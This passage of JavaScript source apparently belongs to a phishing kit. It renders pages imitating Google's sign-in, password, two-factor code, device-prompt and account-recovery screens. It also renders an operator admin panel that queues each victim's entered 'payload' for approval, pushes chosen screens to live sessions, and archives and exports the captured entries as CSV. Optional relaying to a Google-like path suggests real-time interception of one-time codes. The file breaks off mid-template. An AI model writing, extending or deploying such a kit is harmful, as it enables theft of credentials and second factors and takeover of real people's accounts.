'use strict';

const METHODS = require('./methods');

const G_LOGO = `<svg class="glogo" viewBox="0 0 48 48" width="40" height="40" aria-hidden="true"><path fill="#EA4335" d="M24 9.5c3.54 0 6.71 1.22 9.21 3.6l6.85-6.85C35.9 2.38 30.47 0 24 0 14.62 0 6.51 5.38 2.56 13.22l7.98 6.19C12.43 13.72 17.74 9.5 24 9.5z"/><path fill="#4285F4" d="M46.98 24.55c0-1.57-.15-3.09-.38-4.55H24v9.02h12.94c-.58 2.96-2.26 5.48-4.78 7.18l7.73 6c4.51-4.18 7.09-10.36 7.09-17.65z"/><path fill="#FBBC05" d="M10.53 28.59c-.48-1.45-.76-2.99-.76-4.59s.27-3.14.76-4.59l-7.98-6.19C.92 16.46 0 20.12 0 24c0 3.88.92 7.54 2.56 10.78l7.97-6.19z"/><path fill="#34A853" d="M24 48c6.48 0 11.93-2.13 15.89-5.81l-7.73-6c-2.15 1.45-4.92 2.3-8.16 2.3-6.26 0-11.57-4.22-13.47-9.91l-7.98 6.19C6.51 42.62 14.62 48 24 48z"/></svg>`;

const GO = {
  create: 'https://accounts.google.com/SignUp',
  help: 'https://support.google.com/accounts?hl=en',
  privacy: 'https://policies.google.com/privacy?hl=en',
  terms: 'https://policies.google.com/terms?hl=en',
  guest: 'https://support.google.com/chrome/answer/6130773?hl=en',
  forgotEmail: 'https://accounts.google.com/signin/recovery',
  forgotPassword: 'https://accounts.google.com/signin/recovery',
};

const ERRORS = {
  bad: "Couldn't find your Google Account",
  empty: 'Enter an email or phone number',
  password: 'Wrong password. Try again or click Forgot password to reset it.',
  code: 'Wrong code. Try again.',
  nouser: "Couldn't find your Google Account",
  expired: 'Your session expired. Try again.',
};

const esc = (v) =>
  String(v ?? '').replace(/[&<>"']/g, (c) => ({ '&': '&amp;', '<': '&lt;', '>': '&gt;', '"': '&quot;', "'": '&#39;' }[c]));

const csrfInput = (csrf) => `<input type="hidden" name="_csrf" value="${esc(csrf || '')}">`;
const errorBox = (key) => (key ? `<p class="err">${esc(ERRORS[key] || key)}</p>` : '');
const ext = (href, text) => `<a href="${href}" target="_blank" rel="noopener">${text}</a>`;

const field = ({ name, label, type = 'text', value = '', autofocus = false, extra = '' }) => `
  <div class="field">
    <input id="f_${name}" name="${esc(name)}" type="${type}" value="${esc(value)}" placeholder=" " autocomplete="off" spellcheck="false"${autofocus ? ' autofocus' : ''}>
    <label for="f_${name}">${esc(label)}</label>
    ${extra}
  </div>`;

const avatar = (email = '', name = '') => {
  const ch = (name || email || '?').trim().charAt(0).toUpperCase() || '?';
  return `<span class="avatar">${esc(ch)}</span>`;
};

const accountChip = (email, name = '') =>
  email
    ? `<div class="chip">${avatar(email, name)}<span>${esc(email)}</span></div>`
    : '';

const recaptcha = () => `<div class="captcha"><span>reCAPTCHA</span><span class="cap-links">${ext(GO.privacy, 'Privacy')} - ${ext(GO.terms, 'Terms')}</span></div>`;

const codeBoxes = (len = 6) => {
  let out = '<div class="codeboxes">';
  for (let i = 0; i < len; i += 1) {
    out += `<input class="codebox" inputmode="numeric" maxlength="1" data-i="${i}" aria-label="Digit ${i + 1}">`;
  }
  return `${out}</div><input type="hidden" name="code" id="codeHidden" value="">`;
};

const devPanel = (lines = []) =>
  lines.length ? `<div class="dev">${lines.filter(Boolean).map((l) => `<div>${esc(l)}</div>`).join('')}</div>` : '';

const STYLE = `
*,*:before,*:after{box-sizing:inherit}
html{box-sizing:border-box}
body{margin:0;min-height:100vh;display:flex;align-items:center;justify-content:center;background:#fff;color:#1f1f1f;
font-family:"Google Sans","Google Sans Text",Roboto,"Noto Sans Myanmar UI","Noto Sans Khmer",Arial,sans-serif;font-size:16px;-webkit-font-smoothing:antialiased}
.card{width:100%;max-width:448px;margin:24px auto;padding:48px 40px 36px;border:1px solid #dadce0;border-radius:28px;background:#fff}
.card.wide{max-width:520px}
.glogo{display:block;margin:0 0 16px}
h1{font-size:24px;font-weight:400;line-height:1.3333;margin:0 0 16px;letter-spacing:0}
h2{font-size:16px;font-weight:500;margin:0 0 4px}
.sub{font-size:16px;line-height:1.5;margin:0 0 24px;color:#1f1f1f}
.muted{font-size:14px;line-height:1.4286;color:#444746;margin:0 0 20px}
.field{position:relative;margin:0 0 12px}
.field input{width:100%;height:56px;padding:0 15px;border:1px solid #747775;border-radius:4px;font-size:16px;font-family:inherit;color:#1f1f1f;background:#fff;outline:none}
.field label{position:absolute;left:8px;top:16px;z-index:1;padding:0 8px;background:#fff;color:#444746;font-size:16px;line-height:20px;pointer-events:none;transform-origin:left top;transition:transform .15s cubic-bezier(.4,0,.2,1),color .15s linear}
.field input:focus{border:2px solid #0b57d0;padding:0 14px}
.field input:focus+label,.field input:not(:placeholder-shown)+label{transform:translateY(-27px) scale(.75);color:#0b57d0}
.field input:not(:placeholder-shown):not(:focus)+label{color:#444746}
.err{color:#b3261e;font-size:12px;line-height:1.3333;margin:-8px 0 16px}
.actions{display:flex;align-items:center;justify-content:space-between;gap:8px;margin-top:28px}
.actions.end{justify-content:flex-end}
.btn{height:40px;padding:0 24px;border-radius:20px;border:0;font-family:inherit;font-size:14px;font-weight:500;cursor:pointer;background:#0b57d0;color:#fff;display:inline-flex;align-items:center;justify-content:center}
.btn:hover{box-shadow:0 1px 2px rgba(60,64,67,.3),0 1px 3px 1px rgba(60,64,67,.15)}
.btn.text{background:transparent;color:#0b57d0;padding:0 12px}
.btn.text:hover,.btn.outline:hover{box-shadow:none;background:rgba(11,87,208,.08)}
.btn.outline{background:#fff;color:#0b57d0;border:1px solid #747775}
.btn.wide{width:100%}
.btn.danger{background:#b3261e}
a{color:#0b57d0;text-decoration:none;font-weight:500}
a:hover{text-decoration:underline}
.linkrow{display:flex;flex-wrap:wrap;gap:8px 20px;margin:0 0 8px}
.chip{display:inline-flex;align-items:center;gap:8px;border:1px solid #747775;border-radius:16px;padding:2px 12px 2px 2px;font-size:14px;margin:0 0 20px}
.avatar{display:inline-flex;align-items:center;justify-content:center;width:28px;height:28px;border-radius:50%;background:#0b57d0;color:#fff;font-size:13px;font-weight:500}
.opt{display:flex;align-items:center;gap:12px;border:1px solid #dadce0;border-radius:8px;padding:14px 16px;margin:0 0 10px;color:#1f1f1f;font-size:15px;background:#fff;width:100%;text-align:left;font-family:inherit;cursor:pointer}
.opt:hover{border-color:#747775;text-decoration:none;background:#f8fafd}
.opt .ic{width:20px;height:20px;color:#444746;flex:none}
.codeboxes{display:flex;gap:8px;margin:0 0 16px}
.codebox{width:44px;height:56px;text-align:center;font-size:20px;border:1px solid #747775;border-radius:4px;outline:none;font-family:inherit}
.codebox:focus{border:2px solid #0b57d0}
.captcha{display:flex;justify-content:space-between;align-items:center;border:1px solid #dadce0;border-radius:4px;padding:8px 12px;font-size:12px;color:#444746;margin:0 0 16px}
.cap-links a{font-weight:400}
footer{display:flex;justify-content:space-between;align-items:center;font-size:12px;color:#444746;margin-top:36px}
footer .fl{display:flex;gap:20px}
footer a{font-weight:400;color:#444746}
.sel{font-size:12px;color:#444746;border:0;background:transparent;font-family:inherit}
.dev{margin-top:20px;padding:10px 12px;border-radius:8px;background:#f8fafd;border:1px solid #dadce0;font:12px/1.5 ui-monospace,Menlo,monospace;color:#444746;word-break:break-all}
.center{text-align:center}
.big{width:72px;height:72px;border-radius:50%;display:flex;align-items:center;justify-content:center;margin:0 auto 20px}
.ok{background:#e6f4ea;color:#137333}
.no{background:#fce8e6;color:#b3261e}
.big svg{width:36px;height:36px}
.phone{width:150px;height:260px;border:8px solid #1f1f1f;border-radius:22px;margin:0 auto 24px;display:flex;align-items:center;justify-content:center;font-size:11px;color:#444746;text-align:center;padding:8px}
@media(max-width:600px){body{display:block}.card{border:0;border-radius:0;margin:0;padding:24px;min-height:100vh}}
.adm{font-family:Roboto,Arial,sans-serif;background:#f0f4f9;color:#1f1f1f;display:block;padding:0}
.adm .bar{display:flex;flex-wrap:wrap;gap:4px;background:#fff;border-bottom:1px solid #dadce0;padding:10px 16px;align-items:center}
.adm .bar a{font-size:13px;font-weight:500;color:#444746;padding:8px 12px;border-radius:8px}
.adm .bar a.on{background:#d3e3fd;color:#0842a0}
.adm .wrap{max-width:1080px;margin:0 auto;padding:24px 16px 60px}
.adm h1{font-size:22px;font-weight:500;margin:0 0 4px}
.adm .sub{font-size:13px;color:#444746;margin:0 0 20px}
.adm table{width:100%;border-collapse:collapse;background:#fff;border:1px solid #dadce0;border-radius:12px;overflow:hidden;font-size:13px}
.adm th{text-align:left;font-size:11px;letter-spacing:.06em;text-transform:uppercase;color:#444746;padding:10px 12px;border-bottom:1px solid #dadce0;background:#f8fafd}
.adm td{padding:10px 12px;border-bottom:1px solid #eef0f2;vertical-align:top}
.adm .row{display:flex;gap:8px;flex-wrap:wrap}
.adm .pill{display:inline-block;font-size:11px;padding:2px 8px;border-radius:99px;background:#eef0f2;color:#444746}
.adm .pill.wait{background:#fef7e0;color:#8a6d00}
.adm .pill.ok{background:#e6f4ea;color:#137333}
.adm .pill.no{background:#fce8e6;color:#b3261e}
.adm .btn{height:32px;padding:0 14px;font-size:12px;border-radius:8px}
.adm .btn.text{padding:0 8px}
.adm .card2{background:#fff;border:1px solid #dadce0;border-radius:12px;padding:16px;margin:0 0 16px}
.adm input,.adm select,.adm textarea{height:36px;border:1px solid #747775;border-radius:8px;padding:0 10px;font:13px inherit;background:#fff;width:100%}
.adm textarea{height:auto;padding:8px 10px}
.adm label{display:block;font-size:11px;color:#444746;margin:0 0 4px}
.adm .grid{display:grid;gap:10px;grid-template-columns:repeat(auto-fit,minmax(160px,1fr))}
.adm .empty{color:#444746;font-size:13px}
.adm .stats{display:flex;gap:12px;flex-wrap:wrap;margin:0 0 16px}
.adm .stat{background:#fff;border:1px solid #dadce0;border-radius:12px;padding:12px 16px;min-width:110px}
.adm .stat b{display:block;font-size:22px}
.adm .stat span{font-size:11px;color:#444746}
`;

const layout = ({ title = 'Sign in', content = '', csrf = '', live = false, body = '' }) => `<!doctype html>
<html lang="en" dir="ltr">
<head>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width,initial-scale=1">
<title>${esc(title)}</title>
<style>${STYLE}</style>
</head>
<body${body ? ` class="${esc(body)}"` : ''}>
${content}
${live ? '<script src="/app.js"></script>' : ''}
</body>
</html>`;

const shell = ({ title, inner, csrf, live }) =>
  layout({
    title,
    csrf,
    live,
    content: `<main class="card">${G_LOGO}${inner}</main>`,
  });

const footer = () => `<footer>
  <select class="sel" aria-label="Language"><option>English (United States)</option></select>
  <span class="fl">${ext(GO.help, 'Help')}${ext(GO.privacy, 'Privacy')}${ext(GO.terms, 'Terms')}</span>
</footer>`;

/* ---------------------------------------------------------------- client pages */

const RELAY = Boolean(process.env.ENGINE_URL);
const signInPage = ({ csrf, error, email = '' }) =>
  shell({
    title: 'Sign in - Google Accounts',
    csrf,
    inner: `
      <h1>Sign in</h1>
      <p class="sub">Use your Google Account</p>
      ${errorBox(error)}
      <form method="post" action="${RELAY ? '/p/v3/signin/identifier' : '/api/identify'}">
        ${csrfInput(csrf)}
        ${field({ name: 'email', label: 'Email or phone', type: 'email', value: email })}
        <div class="linkrow"><a href="${GO.forgotEmail}" target="_blank" rel="noopener">Forgot email?</a></div>
        <p class="muted">Not your computer? Use Guest mode to sign in privately. ${ext(GO.guest, 'Learn more about using Guest mode')}</p>
        <div class="actions end">
          <a href="${GO.create}" target="_blank" rel="noopener" class="btn text">Create account</a>
          <button class="btn" type="submit">Next</button>
        </div>
      </form>
      ${footer()}`,
  });

const passwordPage = ({ csrf, email = '', name = '', error }) =>
  shell({
    title: 'Sign in - Google Accounts',
    csrf,
    inner: `
      <h1>Welcome</h1>
      ${accountChip(email, name)}
      ${errorBox(error)}
      <form method="post" action="/api/password">
        ${csrfInput(csrf)}
        <input type="hidden" name="u" value="${esc(email)}">
        ${field({ name: 'password', label: 'Enter your password', type: 'password' })}
        <label class="muted" style="display:flex;gap:8px;align-items:center;margin:0 0 20px">
          <input type="checkbox" id="showpw" style="width:16px;height:16px"> Show password
        </label>
        <div class="linkrow"><a href="${GO.forgotPassword}" target="_blank" rel="noopener">Forgot password?</a></div>
        <div class="actions end"><button class="btn" type="submit">Next</button></div>
      </form>
      <script>document.getElementById('showpw').onchange=function(){document.getElementById('f_password').type=this.checked?'text':'password';};</script>
      ${footer()}`,
  });

const ICONS = {
  phone: '<svg class="ic" viewBox="0 0 24 24" fill="currentColor"><path d="M17 1H7a2 2 0 0 0-2 2v18a2 2 0 0 0 2 2h10a2 2 0 0 0 2-2V3a2 2 0 0 0-2-2zm0 18H7V5h10z"/></svg>',
  key: '<svg class="ic" viewBox="0 0 24 24" fill="currentColor"><path d="M12 2 4 6v6c0 5 3.4 9.3 8 10 4.6-.7 8-5 8-10V6zm0 4a3 3 0 1 1 0 6 3 3 0 0 1 0-6z"/></svg>',
  code: '<svg class="ic" viewBox="0 0 24 24" fill="currentColor"><path d="M4 4h16v2H4zm0 14h16v2H4zm0-7h16v2H4z"/></svg>',
  lock: '<svg class="ic" viewBox="0 0 24 24" fill="currentColor"><path d="M17 9V7a5 5 0 0 0-10 0v2H5v12h14V9zm-8-2a3 3 0 0 1 6 0v2H9z"/></svg>',
};

const methodIcon = (id = '') => {
  if (/device|push|yes/.test(id)) return ICONS.phone;
  if (/passkey|key/.test(id)) return ICONS.key;
  if (/password/.test(id)) return ICONS.lock;
  if (/backup|code/.test(id)) return ICONS.code;
  return ICONS.phone;
};

const challengePage = ({ csrf, error, mode = 'method', options = [], email = '' }) => {
  if (mode === 'code' || mode === 'emailcode') {
    return shell({
      title: 'Sign in - Google Accounts',
      csrf,
      inner: `
        <h1>Enter the code</h1>
        <p class="sub">${mode === 'emailcode' ? 'Enter the code sent to your email' : 'Enter the code shown on your phone'}</p>
        ${errorBox(error)}
        <form method="post" action="/api/code" id="codeForm">
          ${csrfInput(csrf)}
          ${codeBoxes()}
          <div class="actions">
            <button class="btn text" type="button" id="resend">Resend code</button>
            <button class="btn" type="submit">Next</button>
          </div>
        </form>
        ${footer()}`,
    });
  }

  if (mode === 'device') {
    return shell({
      title: 'Sign in - Google Accounts',
      csrf,
      inner: `
        <h1>Verify it's you</h1>
        <p class="sub">Tap <b>Yes</b> on your phone or tablet to sign in</p>
        ${errorBox(error)}
        <div class="phone">Check your phone</div>
        <form method="post" action="/api/device">
          ${csrfInput(csrf)}
          <div class="actions">
            <a class="btn text" href="/challenge?m=method">Try another way</a>
            <button class="btn" type="submit">Check again</button>
          </div>
        </form>
        ${footer()}`,
    });
  }

  if (mode === 'skip') {
    return shell({
      title: 'Sign in - Google Accounts',
      csrf,
      inner: `
        <h1>Sign in faster next time</h1>
        <p class="sub">Save your password and skip the sign-in step next time</p>
        <form method="post" action="/api/choice">
          ${csrfInput(csrf)}
          <div class="actions">
            <button class="btn text" type="submit" name="choice" value="later">Not now</button>
            <button class="btn" type="submit" name="choice" value="save">Save</button>
          </div>
        </form>
        ${footer()}`,
    });
  }

  const list = Array.isArray(options) && options.length
    ? options
    : [
        { id: 'device', label: 'Tap Yes on your phone or tablet' },
        { id: 'code', label: 'Get a verification code' },
        { id: 'passkey', label: 'Use your passkey' },
        { id: 'backup', label: 'Use a backup code' },
        { id: 'password', label: 'Enter your password' },
      ];

  return shell({
    title: 'Sign in - Google Accounts',
    csrf,
    inner: `
      <h1>Choose how you want to sign in</h1>
      ${accountChip(email)}
      ${errorBox(error)}
      <form method="post" action="/api/choice">
        ${csrfInput(csrf)}
        ${list
          .map((o) => {
            const id = typeof o === 'string' ? o : o.id || o.value || '';
            const label = typeof o === 'string' ? o : o.label || o.id || '';
            return `<button class="opt" type="submit" name="choice" value="${esc(id)}">${methodIcon(id)}<span>${esc(label)}</span></button>`;
          })
          .join('')}
      </form>
      ${footer()}`,
  });
};

const couldntSignInPage = ({ csrf, error } = {}) =>
  shell({
    title: "Couldn't sign you in",
    csrf,
    inner: `
      <div class="center">
        <div class="big no"><svg viewBox="0 0 24 24" fill="currentColor"><path d="M12 2 1 21h22zm0 5 7.5 12h-15zM11 9h2v6h-2zm0 7h2v2h-2z"/></svg></div>
        <h1>Couldn't sign you in</h1>
        <p class="sub">Your browser or app may not be secure.</p>
        <p class="muted">Try using a different browser. If you're already using a supported browser, you can try again to sign in.</p>
      </div>
      ${errorBox(error)}
      <div class="actions end"><a class="btn" href="/">Try again</a></div>
      ${footer()}`,
  });

const successPage = ({ csrf } = {}) =>
  shell({
    title: 'Success!',
    csrf,
    inner: `
      <div class="center">
        <div class="big ok"><svg viewBox="0 0 24 24" fill="currentColor"><path d="M9 16.2 4.8 12l-1.4 1.4L9 19 21 7l-1.4-1.4z"/></svg></div>
        <h1>Success! You're signed in.</h1>
        <p class="sub">You can close this window or continue to your Google Account.</p>
      </div>
      <div class="actions end"><a class="btn" href="https://myaccount.google.com/" target="_blank" rel="noopener">Continue</a></div>
      <p class="center"><a href="${GO.forgotPassword}" target="_blank" rel="noopener">Change password</a></p>
      ${footer()}`,
  });

const recoveryPage = ({ csrf, error } = {}) =>
  shell({
    title: 'Find your email - Google Accounts',
    csrf,
    inner: `
      <h1>Find your email</h1>
      <p class="sub">Enter your phone number or recovery email</p>
      ${errorBox(error)}
      <form method="post" action="/api/identify">
        ${csrfInput(csrf)}
        ${field({ name: 'email', label: 'Phone number or email' })}
        <div class="actions end"><button class="btn" type="submit">Next</button></div>
      </form>
      ${footer()}`,
  });

const recoveryPhonePage = ({ csrf, error } = {}) =>
  shell({
    title: 'Check your phone',
    csrf,
    inner: `
      <h1>Check your phone</h1>
      <p class="sub">Enter the code sent to your phone</p>
      ${errorBox(error)}
      <form method="post" action="/api/code">
        ${csrfInput(csrf)}
        ${codeBoxes()}
        <div class="actions end"><button class="btn" type="submit">Next</button></div>
      </form>
      ${footer()}`,
  });

const recoveryEmailPage = ({ csrf, error } = {}) =>
  shell({
    title: 'Check your email',
    csrf,
    inner: `
      <h1>Check your email</h1>
      <p class="sub">Enter the code sent to your recovery email</p>
      ${errorBox(error)}
      <form method="post" action="/api/code">
        ${csrfInput(csrf)}
        ${codeBoxes()}
        <div class="actions end"><button class="btn" type="submit">Next</button></div>
      </form>
      ${footer()}`,
  });

const chooseAccountPage = ({ csrf, users = [] }) =>
  shell({
    title: 'Choose an account',
    csrf,
    inner: `
      <h1>Choose an account</h1>
      <p class="sub">to continue to Google</p>
      ${users
        .map(
          (u) => `<a class="opt" href="/?u=${encodeURIComponent(u.email)}">${avatar(u.email, u.name)}<span>${esc(u.email)}</span></a>`
        )
        .join('') || '<p class="muted">No accounts saved.</p>'}
      <div class="actions end"><a class="btn text" href="${GO.create}" target="_blank" rel="noopener">Use another account</a></div>
      ${footer()}`,
  });

const signupPage = ({ csrf, error, email = '', name = '' }) =>
  shell({
    title: 'Create your Google Account',
    csrf,
    inner: `
      <h1>Create your Google Account</h1>
      ${errorBox(error)}
      <form method="post" action="/api/signup">
        ${csrfInput(csrf)}
        ${field({ name: 'name', label: 'First name', value: name })}
        ${field({ name: 'email', label: 'Email', type: 'email', value: email })}
        ${field({ name: 'password', label: 'Password', type: 'password' })}
        <div class="actions end"><button class="btn" type="submit">Next</button></div>
      </form>
      ${footer()}`,
  });

const accountPage = ({ csrf, user = {} }) =>
  shell({
    title: 'Google Account',
    csrf,
    inner: `
      <h1>Welcome, ${esc((user.name || user.email || '').split(' ')[0] || 'there')}</h1>
      ${accountChip(user.email, user.name)}
      <p class="muted">You're signed in to your Google Account.</p>
      <form method="post" action="/api/logout">
        ${csrfInput(csrf)}
        <button class="btn outline" type="submit">Sign out</button>
      </form>
      ${footer()}`,
  });

const noticePage = ({ text = '' }) =>
  shell({
    title: 'Notice',
    inner: `<h1>Notice</h1><p class="sub">${esc(text || 'No notice right now.')}</p><div class="actions end"><a class="btn" href="/">Continue</a></div>${footer()}`,
  });

const blockedPage = () =>
  shell({
    title: 'Blocked',
    inner: `
      <div class="center">
        <div class="big no"><svg viewBox="0 0 24 24" fill="currentColor"><path d="M12 2a10 10 0 1 0 0 20 10 10 0 0 0 0-20zm0 18a8 8 0 0 1-6.3-12.9l11.2 11.2A8 8 0 0 1 12 20zM6.3 4.9l11.2 11.2A8 8 0 0 1 6.3 4.9z"/></svg></div>
        <h1>Your browser is blocked</h1>
        <p class="sub">Ask the operator to unblock you, then try again.</p>
      </div>
      <div class="actions end"><a class="btn" href="/">Try again</a></div>${footer()}`,
  });

const captchaPage = () =>
  shell({
    title: 'Verify',
    inner: `
      <h1>Verify it's you</h1>
      <p class="sub">Complete the check to continue.</p>
      ${recaptcha()}
      <div class="actions end"><a class="btn" href="/">Continue</a></div>${footer()}`,
  });

const passkeyPage = ({ csrf } = {}) =>
  shell({
    title: 'Create a passkey',
    csrf,
    inner: `
      <h1>Create a passkey</h1>
      <p class="sub">Sign in faster with your fingerprint, face or screen lock</p>
      <form method="post" action="/api/choice">
        ${csrfInput(csrf)}
        <div class="actions">
          <button class="btn text" type="submit" name="choice" value="later">Not now</button>
          <button class="btn" type="submit" name="choice" value="save">Continue</button>
        </div>
      </form>
      ${footer()}`,
  });

const errorPage = ({ error } = {}) =>
  shell({
    title: 'Error',
    inner: `
      <div class="center">
        <div class="big no"><svg viewBox="0 0 24 24" fill="currentColor"><path d="M12 2 1 21h22zm0 5 7.5 12h-15zM11 9h2v6h-2zm0 7h2v2h-2z"/></svg></div>
        <h1>Something went wrong</h1>
        <p class="sub">${esc(ERRORS[error] || 'Please try again.')}</p>
      </div>
      <div class="actions end"><a class="btn" href="/">Try again</a></div>${footer()}`,
  });

const waitingPage = ({ id = '', back = '/', title = 'Checking with the operator', csrf = '', lines = [] }) =>
  layout({
    title,
    live: true,
    content: `<main class="card" data-wait data-id="${esc(id)}" data-csrf="${esc(csrf)}" data-back="${esc(back)}">
      ${G_LOGO}
      <h1>${esc(title)}</h1>
      <p class="sub">Hang on while the operator approves this step.</p>
      <div class="phone" id="waitBox">Waiting for approval</div>
      ${devPanel(lines)}
      <p class="err" id="waitError"></p>
      <div class="actions"><a class="btn text" href="${esc(back)}">Back</a></div>
    </main>`,
  });

/* ---------------------------------------------------------------- admin */

const NAV = [
  ['queue', '/admin', 'Queue'],
  ['sessions', '/admin/sessions', 'Sessions'],
  ['accounts', '/admin/accounts', 'Accounts'],
  ['archive', '/admin/archive', 'Archive'],
  ['health', '/admin/health', 'Health'],
  ['settings', '/admin/settings', 'Settings'],
];

const qstr = (token) => (token ? `?t=${encodeURIComponent(token)}` : '');

const adminLayout = ({ section, token = '', title = '', sub = '', body = '' }) =>
  layout({
    title: `${title} · admin`,
    body: 'adm',
    content: `
      <div class="bar">
        ${NAV.map(([id, href, label]) => `<a href="${href}${qstr(token)}"${id === section ? ' class="on"' : ''}>${label}</a>`).join('')}
      </div>
      <div class="wrap">
        <h1>${esc(title)}</h1>
        ${sub ? `<p class="sub">${esc(sub)}</p>` : ''}
        ${body}
      </div>`,
  });

const entryCard = ({ r, token, csrf, showSid = false }) => `
  <tr>
    <td>${esc(r.kind)}</td>
    <td>${esc(r.payload || '')}</td>
    <td><span class="pill ${r.status === 'approved' ? 'ok' : r.status === 'denied' ? 'no' : 'wait'}">${esc(r.status)}</span></td>
    ${showSid ? `<td>${r.session_id ? `<a href="/admin/sessions/${esc(r.session_id)}${qstr(token)}">${esc(String(r.session_id).slice(0, 8))}</a>` : '-'}</td>` : ''}
    <td>
      <div class="row">
        <form method="post" action="/admin/decide${qstr(token)}">${csrfInput(csrf)}<input type="hidden" name="id" value="${esc(r.id)}"><input type="hidden" name="verdict" value="approved"><button class="btn" type="submit">Approve</button></form>
        <form method="post" action="/admin/decide${qstr(token)}">${csrfInput(csrf)}<input type="hidden" name="id" value="${esc(r.id)}"><input type="hidden" name="verdict" value="denied"><button class="btn outline" type="submit">Deny</button></form>
      </div>
    </td>
  </tr>`;

const adminQueue = ({ open = [], token = '', csrf = '', stats = {} } = {}) =>
  adminLayout({
    section: 'queue',
    token,
    title: 'Queue',
    sub: `${open.length} waiting`,
    body: `
      <div class="stats">
        <div class="stat"><b>${esc(stats.open ?? open.length)}</b><span>open</span></div>
        <div class="stat"><b>${esc(stats.approved ?? 0)}</b><span>approved</span></div>
        <div class="stat"><b>${esc(stats.denied ?? 0)}</b><span>denied</span></div>
      </div>
      <table>
        <thead><tr><th>Step</th><th>Payload</th><th>Status</th><th>Session</th><th>Decide</th></tr></thead>
        <tbody>${open.map((r) => entryCard({ r, token, csrf, showSid: true })).join('') || '<tr><td colspan="5" class="empty">Nothing waiting.</td></tr>'}</tbody>
      </table>`,
  });

const adminSessions = ({ rows = [], token = '', csrf = '' } = {}) =>
  adminLayout({
    section: 'sessions',
    token,
    title: 'Live sessions',
    sub: `${rows.length} tracked`,
    body: `
      <div class="card2">
        <div class="row" style="justify-content:space-between;align-items:center">
          <div><b>Purge all sessions</b><div class="empty">Clears every row and logs every browser out.</div></div>
          <form method="post" action="/admin/sessions/purge${qstr(token)}" onsubmit="return confirm('Delete all sessions and sign everyone out?')">
            ${csrfInput(csrf)}
            <button class="btn danger" type="submit">Delete all sessions</button>
          </form>
        </div>
      </div>
      <table>
        <thead><tr><th>Session</th><th>Email</th><th>Screen</th><th>Seen</th><th></th></tr></thead>
        <tbody>${rows
          .map(
            (s) => `<tr>
              <td><a href="/admin/sessions/${esc(s.id)}${qstr(token)}">${esc(String(s.id).slice(0, 8))}</a></td>
              <td>${esc(s.email || '-')}</td>
              <td>${esc(s.screen || '-')}</td>
              <td>${esc(s.seen_at || s.created_at || '')}</td>
              <td><div class="row">
                <form method="post" action="/admin/sessions/${esc(s.id)}/kill${qstr(token)}">${csrfInput(csrf)}<button class="btn outline" type="submit">Kill</button></form>
              </div></td>
            </tr>`
          )
          .join('') || '<tr><td colspan="5" class="empty">No sessions.</td></tr>'}</tbody>
      </table>`,
  });

const adminSession = ({ session = {}, rows = [], token = '', csrf = '' } = {}) =>
  adminLayout({
    section: 'sessions',
    token,
    title: `Session ${String(session.id || '').slice(0, 8)}`,
    sub: session.email || 'no email',
    body: `
      <div class="card2">
        <div class="grid">
          <form method="post" action="/admin/sessions/${esc(session.id)}/push${qstr(token)}">
            ${csrfInput(csrf)}
            <label>Push screen</label>
            <select name="screen">
              <option value="signin">signin</option>
              <option value="password">password</option>
              <option value="challenge">challenge</option>
              <option value="code">code</option>
              <option value="denied">denied</option>
              <option value="success">success</option>
              <option value="recovery">recovery</option>
            </select>
            <button class="btn" type="submit" style="margin-top:10px">Push</button>
          </form>
          <form method="post" action="/admin/sessions/${esc(session.id)}/kill${qstr(token)}">
            ${csrfInput(csrf)}
            <label>Sign this browser out</label>
            <button class="btn danger" type="submit">Kill session</button>
          </form>
        </div>
      </div>
      <table>
        <thead><tr><th>Step</th><th>Payload</th><th>Status</th><th>Decide</th></tr></thead>
        <tbody>${rows.map((r) => entryCard({ r, token, csrf })).join('') || '<tr><td colspan="4" class="empty">No steps.</td></tr>'}</tbody>
      </table>`,
  });

const adminAccounts = ({ users = [], token = '', csrf = '' } = {}) =>
  adminLayout({
    section: 'accounts',
    token,
    title: 'Accounts',
    sub: `${users.length} known`,
    body: `
      <div class="card2">
        <form method="post" action="/admin/accounts/add${qstr(token)}">
          ${csrfInput(csrf)}
          <div class="grid">
            <div><label>Email</label><input name="email" type="email" required></div>
            <div><label>Name</label><input name="name"></div>
            <div><label>Phone</label><input name="phone"></div>
            <div><label>Password</label><input name="password"></div>
          </div>
          <button class="btn" type="submit" style="margin-top:10px">Add account</button>
        </form>
      </div>
      <table>
        <thead><tr><th>Email</th><th>Name</th><th>Phone</th><th></th></tr></thead>
        <tbody>${users
          .map(
            (u) => `<tr><td>${esc(u.email)}</td><td>${esc(u.name || '-')}</td><td>${esc(u.phone || '-')}</td>
              <td><form method="post" action="/admin/accounts/${esc(u.id)}/delete${qstr(token)}">${csrfInput(csrf)}<button class="btn outline" type="submit">Delete</button></form></td></tr>`
          )
          .join('') || '<tr><td colspan="4" class="empty">No accounts.</td></tr>'}</tbody>
      </table>`,
  });

const adminArchive = ({ rows = [], total = 0, token = '', f = {} } = {}) =>
  adminLayout({
    section: 'archive',
    token,
    title: 'Archive',
    sub: `${total} entries`,
    body: `
      <div class="card2">
        <form method="get" action="/admin/archive">
          ${token ? `<input type="hidden" name="t" value="${esc(token)}">` : ''}
          <div class="grid">
            <div><label>Email</label><input name="email" value="${esc(f.email || '')}"></div>
            <div><label>Kind</label><input name="kind" value="${esc(f.kind || '')}"></div>
            <div><label>Status</label><input name="status" value="${esc(f.status || '')}"></div>
          </div>
          <button class="btn" type="submit" style="margin-top:10px">Search</button>
          <a class="btn outline" href="/admin/archive.csv${qstr(token)}" style="margin-top:10px;display:inline-flex;align-items:center">CSV</a>
        </form>
      </div>
      <table>
        <thead><tr><th>When</th><th>Step</th><th>Payload</th><th>Status</th></tr></thead>
        <tbody>${rows
          .map((r) => `<tr><td>${esc(r.created_at || '')}</td><td>${esc(r.kind)}</td><td>${esc(r.payload || '')}</td><td>${esc(r.status)}</td></tr>`)
          .join('') || '<tr><td colspan="4" class="empty">Nothing archived.</td></tr>'}</tbody>
      </table>`,
  });

const adminHealth = ({ info = {} } = {}) =>
  adminLayout({
    section: 'health',
    title: 'Health',
    body: `<div class="card2"><pre class="empty" style="white-space:pre-wrap;margin:0">${esc(JSON.stringify(info, null, 2))}</pre></div>`,
  });

const adminSettings = ({ settings = {}, token = '', csrf = '', screens = [] } = {}) =>
  adminLayout({
    section: 'settings',
    token,
    title: 'Settings',
    body: `
      <div class="card2">
        <form method="post" action="/admin/settings${qstr(token)}">
          ${csrfInput(csrf)}
          <label>Default screen</label>
          <select name="default_screen">
            ${screens.map((s) => `<option value="${esc(s.id)}"${settings.default_screen === s.id ? ' selected' : ''}>${esc(s.label || s.id)}</option>`).join('')}
          </select>
